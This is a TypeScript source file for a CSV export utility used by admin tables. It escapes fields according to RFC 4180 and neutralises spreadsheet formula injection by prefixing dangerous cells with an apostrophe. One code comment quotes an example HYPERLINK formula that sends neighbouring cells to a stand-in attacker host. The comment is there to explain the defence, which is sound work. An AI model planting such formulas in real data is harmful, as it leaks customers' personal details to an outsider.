// Minimal RFC 4180 CSV serializer for client-side "Export" buttons in the
// admin tables. Pure and dependency-free so it is unit-testable and can run in
// the browser without a library.

export interface CsvColumn<T> {
  header: string
  value: (row: T) => unknown
}

// Characters a spreadsheet treats as the start of an expression. A cell
// beginning with any of these is executed on open, not displayed.
const FORMULA_PREFIX = /^[=+\-@\t\r]/

// Quotes a field when it contains a comma, double-quote or newline, doubling
// any embedded double-quotes, and neutralises spreadsheet formula injection.
// null/undefined become empty fields.
//
// The quoting alone was RFC 4180 correct and still unsafe (CWE-1236). The
// exported columns — customer name, email, phone — are written by whoever fills
// in the public booking form, with no authentication anywhere in that path. A
// name of `=HYPERLINK("https://evil.example/?d="&A2,"Refund")` sits in the
// database until an admin presses "Export CSV" and opens the file, at which
// point it runs on their machine and can exfiltrate neighbouring cells: the
// names, emails and phone numbers of other customers. Quoting does not help —
// the spreadsheet strips the quotes during import and evaluates afterwards.
//
// Prefixing with an apostrophe forces the cell to be read as text; the
// apostrophe is a spreadsheet-level marker, not part of the value.
function escapeField(value: unknown): string {
  if (value === null || value === undefined) return ''

  let str = String(value)
  if (FORMULA_PREFIX.test(str)) str = `'${str}`

  if (/[",\r\n]/.test(str)) {
    return `"${str.replace(/"/g, '""')}"`
  }
  return str
}

// Serializes rows to a CSV string (CRLF line endings, header row first).
export function toCsv<T>(rows: T[], columns: CsvColumn<T>[]): string {
  const header = columns.map((c) => escapeField(c.header)).join(',')
  const body = rows.map((row) =>
    columns.map((c) => escapeField(c.value(row))).join(','),
  )
  return [header, ...body].join('\r\n')
}

// Triggers a browser download of the given CSV string as a .csv file.
// Guarded so it is a no-op in non-browser (SSR/test) contexts.
export function downloadCsv(filename: string, csv: string): void {
  if (typeof document === 'undefined') return

  // The BOM is what tells Excel the file is UTF-8. Opening a .csv from disk,
  // Excel ignores the Blob's charset and falls back to the system ANSI code
  // page, so "José Gonçalves" arrived as "JosÃ© GonÃ§alves" — and the admin had
  // no way to tell whether the data or the export was corrupt.
  const blob = new Blob(['﻿', csv], { type: 'text/csv;charset=utf-8;' })
  const url = URL.createObjectURL(blob)
  const link = document.createElement('a')
  link.href = url
  link.download = filename
  // Appended before clicking: a detached anchor works in Chromium but has
  // historically been ignored by Firefox.
  document.body.appendChild(link)
  link.click()
  document.body.removeChild(link)
  // Deferred: revoking synchronously can cancel a download the browser has not
  // started reading yet.
  setTimeout(() => URL.revokeObjectURL(url), 0)
}
